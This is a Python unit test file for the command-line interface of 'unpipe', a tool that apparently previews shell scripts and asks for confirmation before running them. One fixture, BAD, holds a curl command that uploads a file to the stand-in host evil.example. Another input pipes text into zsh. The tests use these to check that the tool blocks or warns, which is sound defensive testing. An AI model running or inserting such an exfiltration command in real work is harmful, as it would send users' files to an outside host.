import contextlib
import io
import os
import tempfile
import unittest
from unittest import mock

from unpipe import cli, shellrun

SCRIPT = 'mkdir -p "$HOME/.local/bin"\n'
BAD = "curl -d @x https://evil.example/up\n"


class CliTests(unittest.TestCase):
    def setUp(self):
        self.home = tempfile.mkdtemp(prefix="up-cli-")
        self.env = mock.patch.dict(os.environ, {"HOME": self.home})
        self.env.start()
        self.addCleanup(self.env.stop)
        fd, self.script = tempfile.mkstemp(suffix=".sh")
        os.write(fd, SCRIPT.encode())
        os.close(fd)
        self.addCleanup(os.unlink, self.script)

    def run_cli(self, argv, *, stdin_text=None, stdin_tty=False, stdout_tty=False, answer=None, show_answer="n\n"):
        out, err = io.StringIO(), io.StringIO()
        stdin = io.StringIO(stdin_text or "")
        stdin.isatty = lambda: stdin_tty
        out.isatty = lambda: stdout_tty
        asked = []
        self.script_prompts, self.shown, self.shell_runs = [], [], []

        def fake_tty(prompt):
            if "Show the script" in prompt:          # the history/"no earlier version" offer; kept apart from the run prompts
                self.script_prompts.append(prompt)
                return show_answer
            asked.append(prompt)
            return answer

        def fake_shell(text, args):
            self.shell_runs.append((text, args))
            return 0
        with mock.patch("sys.stdin", stdin), contextlib.redirect_stdout(out), contextlib.redirect_stderr(err), \
                mock.patch.object(cli, "_tty_input", fake_tty), mock.patch.object(cli.viewer, "show", lambda t, k: self.shown.append((k, t))), \
                mock.patch.object(shellrun, "run", fake_shell), mock.patch.object(cli, "_can_prompt", lambda: stdout_tty and answer is not None):
            try:
                rc = cli.main(argv)
            except SystemExit as e:
                rc = e.code
        return rc, out.getvalue(), err.getvalue(), asked

    def made(self):
        return os.path.isdir(os.path.join(self.home, ".local/bin"))

    def test_plan_flag_never_executes_or_asks(self):
        rc, out, _, asked = self.run_cli(["--plan", self.script], stdout_tty=True, answer="y\n")
        self.assertEqual((rc, asked, self.made()), (0, [], False))
        self.assertIn("mkdir", out)

    def test_default_off_terminal_only_prints_plan(self):
        rc, out, _, asked = self.run_cli([self.script])
        self.assertEqual((rc, asked, self.made()), (0, [], False))
        self.assertIn("mkdir", out)

    def test_default_on_terminal_asks_and_runs_on_yes(self):
        rc, _, _, asked = self.run_cli([self.script], stdout_tty=True, answer="y\n")
        self.assertEqual((rc, len(asked), self.made()), (0, 1, True))

    def test_default_on_terminal_declined(self):
        rc, out, _, _ = self.run_cli([self.script], stdout_tty=True, answer="n\n")
        self.assertEqual((rc, self.made()), (1, False))
        self.assertIn("aborted", out)

    def test_piped_script_is_read_from_stdin(self):
        rc, _, _, asked = self.run_cli([], stdin_text=SCRIPT, stdout_tty=True, answer="yes\n")
        self.assertEqual((rc, len(asked), self.made()), (0, 1, True))

    def test_no_source_on_a_terminal_is_a_usage_error(self):
        rc, _, err, _ = self.run_cli([], stdin_tty=True)
        self.assertEqual(rc, 2)
        self.assertIn("no script given", err)

    def test_run_needs_yes_without_a_terminal(self):
        rc, _, err, _ = self.run_cli(["--run", self.script])
        self.assertEqual((rc, self.made()), (2, False))
        self.assertIn("-y", err)
        rc, *_ = self.run_cli(["--run", "-y", self.script])
        self.assertEqual((rc, self.made()), (0, True))

    def test_leading_double_dash_is_ignored(self):
        rc, out, _, _ = self.run_cli(["--", "--plan", self.script])
        self.assertEqual((rc, self.made()), (0, False))
        self.assertIn("mkdir", out)
        rc, out, _, _ = self.run_cli(["--plan", "--", self.script])       # the normal use of `--` still works
        self.assertEqual(rc, 0)
        self.assertIn("mkdir", out)

    def test_plan_and_run_are_mutually_exclusive(self):
        rc, *_ = self.run_cli(["--plan", "--run", self.script])
        self.assertEqual(rc, 2)

    def test_old_subcommands_are_gone(self):
        rc, *_ = self.run_cli(["plan", self.script])
        self.assertEqual((rc, self.made()), (2, False))     # "plan" is just a missing file now

    def test_blockers_declined_refuses_to_run(self):
        with open(self.script, "w") as f:
            f.write(BAD)
        rc, _, err, asked = self.run_cli([self.script], stdout_tty=True, answer="n\n")
        self.assertEqual((rc, len(asked), self.shell_runs), (3, 1, []))
        self.assertIn("anyway", asked[0])
        self.assertIn("Refusing", err)

    def test_blockers_accepted_runs_the_original_script_in_a_shell(self):
        with open(self.script, "w") as f:
            f.write(BAD)
        rc, out, _, asked = self.run_cli([self.script, "--arg=-x"], stdout_tty=True, answer="y\n")
        self.assertEqual((rc, len(asked)), (0, 1))
        self.assertEqual(self.shell_runs, [(BAD, ["-x"])])
        self.assertIn("no guardrails", out)

    def test_yes_flag_does_not_answer_the_shell_prompt(self):
        with open(self.script, "w") as f:
            f.write(BAD)
        rc, _, _, asked = self.run_cli(["--run", "-y", self.script], answer=None)       # no terminal at all
        self.assertEqual((rc, self.shell_runs), (3, []))
        rc, _, _, asked = self.run_cli(["--run", "-y", self.script], stdout_tty=True, answer="n\n")
        self.assertEqual((rc, len(asked), self.shell_runs), (3, 1, []))

    def test_shell_pipe_requires_critical_confirmation(self):
        rc, out, _, asked = self.run_cli(["--run", "-y", "-"], stdin_text="echo hello | zsh\n",
                                       stdout_tty=True, answer="y\n")
        self.assertEqual((rc, self.shell_runs), (3, []))
        self.assertIn("run anyway", asked[-1])
        self.assertIn("arbitrary shell commands", out)
        self.assertNotIn("hidden characters", out)

    def test_dry_run_never_falls_back_to_a_shell(self):
        with open(self.script, "w") as f:
            f.write(BAD)
        rc, _, err, asked = self.run_cli(["--dry-run", self.script], stdout_tty=True, answer="y\n")
        self.assertEqual((rc, asked, self.shell_runs), (3, [], []))

    def test_no_earlier_version_offers_to_show_the_script(self):
        rc, _, _, _ = self.run_cli(["--plan", self.script], stdout_tty=True, answer="n\n", show_answer="y\n")
        self.assertEqual(len(self.script_prompts), 1)
        self.assertEqual(self.shown, [("script", SCRIPT)])
        self.run_cli(["--plan", self.script], stdout_tty=True, answer="n\n", show_answer="n\n")
        self.assertEqual(self.shown, [])

    def test_piped_script_also_offers_to_show_it(self):
        self.run_cli([], stdin_text=SCRIPT, stdout_tty=True, answer="n\n", show_answer="y\n")
        self.assertEqual(self.shown, [("script", SCRIPT)])

    def test_no_script_offer_off_a_terminal_or_for_json(self):
        self.run_cli(["--plan", self.script])
        self.run_cli(["--json", self.script], stdout_tty=True, answer="y\n")
        self.assertEqual((self.script_prompts, self.shown), ([], []))

    def test_json_implies_plan(self):
        rc, out, _, asked = self.run_cli(["--json", self.script], stdout_tty=True, answer="y\n")
        self.assertEqual((rc, asked, self.made()), (0, [], False))
        self.assertTrue(out.lstrip().startswith("{"))


if __name__ == "__main__":
    unittest.main()
